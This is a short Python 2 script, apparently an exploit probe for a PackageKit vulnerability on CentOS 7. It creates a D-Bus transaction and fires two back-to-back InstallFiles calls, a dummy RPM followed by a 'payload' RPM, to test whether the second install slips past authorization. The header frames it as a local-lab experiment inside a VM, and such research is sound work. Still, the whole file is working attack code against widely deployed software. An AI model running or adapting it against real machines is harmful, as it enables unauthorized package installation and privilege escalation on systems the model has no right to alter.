#!/usr/bin/env python2
# -*- coding: utf-8 -*-
# Local-lab probe for CVE-2026-41651 precondition on CentOS 7.9 (PackageKit 1.1.10):
# python2 + dbus-python port of the D-Bus call sequence (CreateTransaction + double InstallFiles),
# used because CentOS 7 base has no python3-gi. Runs INSIDE the VPS-local KVM VM as labuser.
import dbus, dbus.mainloop.glib, gobject, sys, os

dbus.mainloop.glib.DBusGMainLoop(set_as_default=True)
bus = dbus.SystemBus()
pk = bus.get_object('org.freedesktop.PackageKit', '/org/freedesktop/PackageKit')
tid = pk.CreateTransaction(dbus_interface='org.freedesktop.PackageKit')
tid = str(tid)
print("tid=%s" % tid)
tx = bus.get_object('org.freedesktop.PackageKit', tid)
iface = dbus.Interface(tx, 'org.freedesktop.PackageKit.Transaction')

events = []
loop = gobject.MainLoop()

def on_err(code, details):
    events.append(("ErrorCode", int(code), str(details)))
def on_fin(exit_code, runtime):
    events.append(("Finished", int(exit_code)))
def on_pkg(pkg_id, summary):
    events.append(("Package", str(pkg_id)))
def on_r1(*a):
    events.append(("reply1",))
def on_e1(e):
    events.append(("err1", str(e)))
def on_r2(*a):
    events.append(("reply2",))
def on_e2(e):
    events.append(("err2", str(e)))

tx.connect_to_signal('ErrorCode', on_err, dbus_interface='org.freedesktop.PackageKit.Transaction')
tx.connect_to_signal('Finished', on_fin, dbus_interface='org.freedesktop.PackageKit.Transaction')
tx.connect_to_signal('Package', on_pkg, dbus_interface='org.freedesktop.PackageKit.Transaction')

dummy = sys.argv[1] if len(sys.argv) > 1 else '/tmp/pk_dummy.rpm'
payload = sys.argv[2] if len(sys.argv) > 2 else '/tmp/pk_payload.rpm'
print("dummy=%s payload=%s" % (dummy, payload))
try:
    iface.InstallFiles(dbus.UInt64(4), dbus.Array([dummy], signature='s'), signature='tas',
                       reply_handler=on_r1, error_handler=on_e1)
    iface.InstallFiles(dbus.UInt64(0), dbus.Array([payload], signature='s'), signature='tas',
                       reply_handler=on_r2, error_handler=on_e2)
except Exception as e:
    events.append(("exc", str(e)))

def stop():
    loop.quit()
    return False
gobject.timeout_add(10000, stop)
loop.run()
print("events=%r" % (events,))
